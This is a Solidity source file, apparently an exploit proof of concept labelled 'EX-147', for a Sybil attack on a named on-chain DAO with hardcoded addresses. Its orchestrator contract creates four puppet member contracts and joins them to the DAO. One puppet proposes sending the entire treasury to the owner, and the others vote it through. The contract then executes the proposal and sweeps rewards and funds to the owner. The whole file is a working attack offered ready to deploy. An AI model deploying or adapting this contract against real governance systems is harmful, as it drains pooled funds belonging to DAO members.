// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface ITemplX {
    function join(address recipient, address referral) external;
    function entryFee() external view returns (uint256);
    function memberCount() external view returns (uint64);
}
interface IGovernanceX {
    function propose(address[] calldata targets, uint256[] calldata values, bytes[] calldata calldatas, string calldata description) external returns (uint256);
    function vote(uint256 proposalId, uint8 support) external;
    function execute(uint256 proposalId) external;
}
interface ITreasuryX {
    function execute(address target, uint256 value, bytes calldata data) external returns (bytes memory);
}
interface IMemberPoolX {
    function claimRewards(address member) external;
    function getClaimableRewards(address member) external view returns (uint256);
}

/// @notice Minimal member-agent contract used by SybilOrchestrator.
contract SybilVoter {
    address public immutable controller;
    constructor() { controller = msg.sender; }
    modifier onlyController() { require(msg.sender == controller, "only controller"); _; }

    function approveToken(address token, address spender, uint256 amount) external onlyController {
        require(IERC20X(token).approve(spender, amount), "approve failed");
    }
    function propose(address gov, address[] calldata targets, uint256[] calldata values, bytes[] calldata calldatas, string calldata desc) external onlyController returns (uint256) {
        return IGovernanceX(gov).propose(targets, values, calldatas, desc);
    }
    function vote(address gov, uint256 pid, uint8 support) external onlyController {
        IGovernanceX(gov).vote(pid, support);
    }
    function claim(address pool) external onlyController {
        IMemberPoolX(pool).claimRewards(address(this));
    }
    function sweep(address token, address to) external onlyController {
        require(IERC20X(token).transfer(to, IERC20X(token).balanceOf(address(this))), "sweep failed");
    }
}

/// @notice EX-147 templ.fun sproto-studio Democracy Sybil executor (single-owner orchestration).
/// @dev Deploy, fund with BITCOIN >= 432.7875 (or exact required amount), then approveTokens/joinAll/proposeAndVote.
///      After createdAt + 259200s (3 days), call executeAndClaim. Any revert returns state atomically.
contract SybilOrchestrator {
    address public constant TEMPL = 0xFF031AbA4aCEa7ad14cF963194AaB3E9b77415F5;
    address public constant TREASURY = 0x43b39Ab02AB44ff48Fcd5946aD564c1f469089Bd;
    address public constant MEMBER_POOL = 0x98A1F6eB5AE951bc2DC62e127157e109A59267c7;
    address public constant GOV = 0xFc2D3D067196E9D743cF06AA8898fa7d66CfF3d8;
    address public constant BITCOIN = 0x2a06A17CBC6d0032Cac2c6696DA90f29D39a1a29;

    address public owner;
    SybilVoter[4] public agents;
    uint256 public pid;
    uint256 public drainAmount;

    event Joined(uint256 indexed idx, address agent, uint256 fee);
    event Proposed(uint256 indexed pid, uint256 drainable);
    event Executed(uint256 indexed pid, uint256 recipientGain);

    constructor() {
        require(block.chainid == 8453, "EX147: wrong chain");
        owner = msg.sender;
        for (uint256 i; i < 4; ++i) agents[i] = new SybilVoter();
    }
    modifier onlyOwner() { require(msg.sender == owner, "EX147: only owner"); _; }

    function approveTokens() external onlyOwner {
        require(IERC20X(BITCOIN).approve(TEMPL, type(uint256).max), "approve templ");
        require(IERC20X(BITCOIN).approve(GOV, type(uint256).max), "approve gov");
    }

    function joinAll() external onlyOwner {
        uint256[4] memory fees;
        fees[0] = ITemplX(TEMPL).entryFee();
        ITemplX(TEMPL).join(address(agents[0]), address(0));
        emit Joined(0, address(agents[0]), fees[0]);
        for (uint256 i = 1; i < 4; ++i) {
            fees[i] = ITemplX(TEMPL).entryFee();
            ITemplX(TEMPL).join(address(agents[i]), address(agents[0]));
            emit Joined(i, address(agents[i]), fees[i]);
        }
    }

    function proposeAndVote() external onlyOwner {
        uint256 proposalFee = ITemplX(TEMPL).entryFee() * 2500 / 10_000;
        drainAmount = IERC20X(BITCOIN).balanceOf(TREASURY) + proposalFee;
        require(IERC20X(BITCOIN).transfer(address(agents[0]), proposalFee), "fund prop fee");
        agents[0].approveToken(BITCOIN, GOV, type(uint256).max);
        address[] memory targets = new address[](1);
        targets[0] = TREASURY;
        uint256[] memory values = new uint256[](1);
        bytes[] memory datas = new bytes[](1);
        datas[0] = abi.encodeWithSelector(ITreasuryX.execute.selector, BITCOIN, uint256(0), abi.encodeWithSelector(IERC20X.transfer.selector, owner, drainAmount));
        pid = agents[0].propose(GOV, targets, values, datas, "EX147 sybil");
        for (uint256 i = 1; i < 4; ++i) agents[i].vote(GOV, pid, 1);
        emit Proposed(pid, drainAmount);
    }

    function executeAndClaim() external onlyOwner {
        uint256 beforeBal = IERC20X(BITCOIN).balanceOf(owner);
        IGovernanceX(GOV).execute(pid);
        for (uint256 i; i < 4; ++i) {
            if (IMemberPoolX(MEMBER_POOL).getClaimableRewards(address(agents[i])) > 0) {
                agents[i].claim(MEMBER_POOL);
            }
            agents[i].sweep(BITCOIN, owner);
        }
        uint256 bal = IERC20X(BITCOIN).balanceOf(address(this));
        if (bal > 0) require(IERC20X(BITCOIN).transfer(owner, bal), "sweep orchestrator");
        emit Executed(pid, IERC20X(BITCOIN).balanceOf(owner) - beforeBal);
    }
    receive() external payable {}
}
